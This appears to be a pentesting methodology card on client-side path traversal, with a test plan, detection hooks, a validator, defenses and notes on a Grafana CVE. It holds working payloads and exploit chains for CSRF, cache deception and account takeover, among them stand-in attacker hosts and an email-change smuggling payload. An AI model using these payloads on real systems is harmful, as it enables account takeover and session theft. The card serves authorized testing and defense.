# Client-Side Path Traversal (CSPT / OSRF)

`pentesting-web/client-side-path-traversal.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/client-side-path-traversal.md)

> Attacker-controlled data injected with ../ into a URL path built by front-end JS makes the victim's authenticated browser send same-origin requests to unintended endpoints, enabling CSRF/OSRF, cache deception, open-redirect/XSS chains and account takeover.

## Fire when you see (fingerprints)
- SPA code concatenating route params/slugs/IDs into fetch()/XHR paths (React Router, Next.js dynamic routes, Vue router params, Angular ActivatedRoute)
- Frontend API wrappers that prepend /api/ or /proxy/ and auto-attach auth headers/cookies
- UI gadgets (download/export buttons, image galleries) appending user-controlled fragments or file extensions to endpoints
- history.pushState / router.navigate helpers reconstructing URLs at hydration
- CMS/feature-flag content generating <link>/<style>/@import URLs
- Request builders like "/api/v2/teams/"+teamId+"/invites/"+inviteId
- Grafana /public/plugins/<plugin-id>/... paths


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm SPA code (on the primary or a secondary origin) concatenates a user-controlled param/slug/ID into a `fetch()`/XHR PATH (not just a form-encoded verb body) — an `/api/…/${id}` wrapper, download/export URL, image gallery, a CDN-host asset path, or `history.pushState` rebuild · *expect:* a path-building sink taking attacker input found in the bundle · *→* pass: P1 · fail: every data request is a single exact-match form-encoded verb POST with no path concat → class absent on that origin — check the OTHER origin before refuting.
- [P0.2] controlled attacker + victim account B (both owned); proxy on; DevTools Initiator stack + the fetch/XHR/pushState hook snippet (see card Detection) installed. Operator fires staged rungs manually. *note:* even if the server's verb-dispatcher is exact-match SERVER-side, CSPT lands in the BROWSER's request builder — server-side exact-match does not immunize a client that builds path-based URLs. Baseline the candidate's pre-dispatch URL string.

**P1 · Surface mapping**
- [P1.1] Primary-origin sinks: frontend API wrappers prepending `/api/`·`/proxy/` that auto-attach auth (the session cookie / CSRF token), and any `"/seg/"+id+"/sub/"+id2` builder.
- [P1.2] Secondary-origin sinks: dynamic route params → fetch paths (separate bundle, its own session cookie) — a distinct surface from the primary origin.
- [P1.3] UI-gadget sinks: download/export (e.g. an invoice-download), key-redeem and image flows building CDN-host paths from product/order IDs + file extensions.
- [P1.4] stored/hydration sinks: `history.pushState`/`router.navigate` rebuilders and routing hints in IndexedDB/localStorage reinjected pre-hydration.

**P2 · Detection probes**
- [P2.1] *do:* run the fetch/XHR/pushState hooks, log inputs matching `/\.\.\//`, flag `init.credentials==='include'` (see card Detection), then drive the UI · *expect:* a `../`-bearing, credentialed request builder logs · *→* pass: P3 · fail: no sink consumes traversal → refute that origin.
- [P2.2] *do:* inject a single `../` into a path param, diff the pre-dispatch URL string against the path/query in the Network panel via the Initiator trace · *expect:* the dot segment resolves and retargets to a sibling same-origin path · *→* pass: P3 · fail: param validated/rejected → next sink.
- [P2.3] *do:* double-decode probe — supply `%252e%252e/` and watch for frontend normalization to `../` before the wire, often inside base64 JSON bodies referencing route state · *expect:* the frontend collapses it pre-dispatch · *→* pass: P3.

**P3 · Confirmation**
- [P3.1] *do:* baseline (benign id) vs one-changed-variable (id = traversal payload) · *expect:* the authenticated request lands on a DIFFERENT same-origin endpoint than intended, carrying cookies/the session CSRF token, returning a 200/actioned response, reproducibly (the `URL` constructor is NOT a defense — it deliberately resolves dot segments) · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* read-retarget — `?doc=../../v1/…` point an authed GET at a sibling read endpoint · *expect:* one record returned · *→* pass: P4.2. *floor:* if third-party PII surfaces, ONE redacted record proves it, then STOP.
- [P4.2] *do:* CSPT→CSRF/OSRF — escape to a state-changing verb (e.g. email-change/payment/account-switch/order-cancel) on account B · *expect:* the action fires without the normal session CSRF path · *→* pass: P4.3. *floor:* own account B only.
- [P4.3] *do:* delimiter smuggling — encode `?`/`&` (`%3F`/`%26`) so `URLSearchParams` returns them inside one param and the second parse promotes them to query delimiters (use the `teamId=../../../…%3F…%26x=x` + `inviteId=../` pattern in Payloads, adapted to the verb path) · *expect:* an effective state-change request with attacker-controlled query, e.g. `PUT …?email=attacker@…` · *→* pass: P5. *floor:* own account B.

**P5 · Escalation & chaining**
- [P5.1] CSPT→ATO: delimiter-smuggle an email-change verb to set primary email to attacker → password-reset link lands on attacker → takeover of account B; then `2fa-bypass.md` via the read-side prototype-chain lookup to defeat the TOTP/WebAuthn gate. ceiling: full ATO.
- [P5.2] CSPT→open-redirect→XSS: traversal lands on an open-redirect endpoint bouncing to attacker JS, or feeds a reflected analytics-tag `@js:`-style eval sink → XSS → session hijack (chain `open-redirect.md`, `xss`).
- [P5.3] CSPT→cache-deception: retarget an auth fetch to a static-suffix variant (`../../v1/token.css`) → read back anonymously. *floor/note:* if web-cache-deception was remediated and the CDN strips the query string — expect this rung BLOCKED-BY-CONTROL; confirm `X-Cache`/`Cache-Control: public` behavior before any claim, likely refute.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture the pre-dispatch URL string (hook log) + the Network-panel effective path + Initiator stack + baseline-vs-traversal req/resp + before/after account-B state (email/action changed); screen-record (program prefers video). Run the 8-gate. Severity = demonstrated ceiling: sensitive-action CSRF = High, completed ATO = Critical, a same-origin read with no sensitive sink = Low/Med. Honest-severity: only claim ATO if the email-change→reset→login on B is actually completed.

**P7 · Write-back**
- record per-sink confirmed / refuted / blocked-by-control + which chain landed to this card's `## Live results` and engagement memory. The cache-deception refute (prior WCD remediation + CDN query-strip) is first-class — log it so it is not re-fired; a verb-dispatcher-only origin with no path-building sink is likewise a logged refute, not a silent gap.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** baseline (benign id → request lands on the intended same-origin endpoint) vs one-changed-variable (id = `../` payload), replayed in a controlled browser: the AUTHENTICATED request provably retargets to a DIFFERENT same-origin path — shown by diffing the pre-dispatch URL string (fetch/XHR/pushState hook) against the Network-panel effective path via the Initiator stack — carrying the victim's cookies/session CSRF token, and either returns a sibling record (read-retarget) or lands a state change on the operator's OWN account B (CSPT→CSRF/OSRF), reproducibly. INCLUDE a logged-out negative control: the same retargeted request with NO session must be DENIED (proves the cookies actioned it, not an open endpoint). The `URL` constructor resolving the dot segments is NOT a defense.
- **Success shapes:** read-retarget (`?doc=../../v1/…` → one sibling record); CSPT→CSRF to a state-changing verb (e.g. email-change/payment/account-switch/order-cancel) on account B; delimiter-smuggling across two parses (`teamId=../../../api/v2/user%3Femail=…%26x=x` + `inviteId=../` → effective `PUT …?email=attacker@…`); dot-segment variants (`..;/`, `%2e%2e/`, double-encoded `%252e%252e/`, `_method=POST`). Judge each retarget against the per-role access map. Reject: param validated/rejected before concat, or a byte-identical request = true negative.
- **Benign proof (floor):** own accounts (A + victim B); if third-party PII surfaces on a read-retarget, ONE redacted record then STOP; own-account-B only for any state change; claim ATO only if the email-change→reset→login on B is actually completed. The cache-deception rung may be BLOCKED-BY-CONTROL (prior WCD remediation + CDN query-strip) — verify `X-Cache`/`Cache-Control` before any claim (likely refute).
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Low/Med — a same-origin read with no sensitive sink; High — sensitive-action CSRF on account B; Critical — completed ATO. Precondition = a client path-building sink taking attacker input, recorded separately.
- **Fallback:** clean deterministic oracle (pre-dispatch-vs-wire URL diff + before/after account-B state + logged-out negative control); where the retarget's authorization is role-nuanced, a judge grounded in the per-role access map + threat model (three-way verdict).

**Dedup:** per-input · key = the path-building sink (route-template of the request-builder) + the retargeted verb/endpoint — each sink is its own fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Use DevTools Initiator stack to trace an unexpected request back to its URL builder
- Diff the URL string immediately before dispatch against the path/query shown in the Network panel
- Hook window.fetch / XMLHttpRequest.prototype.open / history.pushState and log inputs matching /\.\.\//, flag init.credentials==='include'
- Watch for /api/%252e%252e/ double-decoded patterns, often inside base64 JSON bodies referencing route state
- Eval Villain extension to watch attacker-controlled sources reaching JS sinks; CSPT Burp Extension to cluster source->sink and reissue canary PoCs
- Edit routing hints in IndexedDB/localStorage with traversal payloads and reload (reinjected pre-hydration)


## Exploitation
- Inject ../ into a path param to retarget an authenticated request to a sibling endpoint on same origin (cookies/auth headers ride along)
- CSPT->CSRF/OSRF: escape intended resource path to re-enter sensitive POST/PUT/DELETE (password reset, payment approval, access revocation)
- Delimiter smuggling across two URL parses: encode ? and & (%3F/%26) so URLSearchParams returns them inside one param, second parse promotes them to query delimiters — e.g. teamId=../../../api/v2/user%3Femail=attacker%40example.com%26x=x + inviteId=../ yields effective PUT /api/v2/user?email=attacker@example.com
- CSPT->cache deception: retarget auth fetch to a static-looking suffix variant (../../v1/token.css) the CDN caches under a public key, then read back anonymously
- CSPT->open redirect->XSS/SSRF: traversal lands on an open-redirect endpoint bouncing to attacker JS/SSRF
- Grafana CVE-2025-4123: /public/plugins/../../../../..//attacker.example/poc/module.js loads attacker plugin module -> XSS (or full-read SSRF with Image Renderer installed)


## Escalation
- CSPT delimiter-smuggling changes primary email -> password-reset link to attacker -> account takeover
- ATO chain then defeats 2FA via a separate read-side JS prototype-chain lookup bypass
- Cache-deception variant: cached auth response (token) retrieved anonymously -> ATO
- XSS via plugin-module load -> session hijack / full account takeover (Grafana)


## Bypasses
- URL constructor is NOT a defense — it deliberately resolves dot segments
- Dot-segment variants: ..;/ , %2e%2e/ , %2e./%2e/ , double-encoded %252e%252e/ , UTF-8 homoglyphs
- Static-suffix tricks to flip CDN caching: .css .json .js .jpg ; matrix params
- _method=POST override combined with traversal to re-target destructive verbs


## Payloads
```
?doc=../../v1/admin/users
?file=../../v1/token.css
?next=..%2f..%2f..%2flogin/callback/%3FreturnUrl=https://attacker.tld/x
?action=../../payments/approve/.json&_method=POST
teamId=../../../api/v2/user%3Femail=attacker%40example.com%26x=x (inviteId=../)
/public/plugins/../../../../..//attacker.example/poc/module.js
```


## Tools
- CSPT Burp Extension (Doyensec)
- Eval Villain browser extension
- CSPT Playground (docker compose up)
- Chrome DevTools Initiator stack / Network panel
- custom fetch/XHR/pushState hooks


## Notes
- CSPT is same-origin client-side only — the traversal lands in the browser's own request builder, not the server filesystem
- Defense: validate each identifier against expected grammar, reject path/query delimiters before concatenation, allowlist final method + normalized pathname
- Grafana CVE-2025-4123 works without Editor perms and with anonymous access enabled; fixed in 10.4.18+security-01 / 11.x+security-01 lines / 12.0.0+security-01


## Related
- csrf-cross-site-request-forgery.md
- cache-deception/README.md
- open-redirect.md
- account-takeover.md
- 2fa-bypass.md
- deserialization/nodejs-proto-prototype-pollution (read-side prototype-chain lookup bypass)

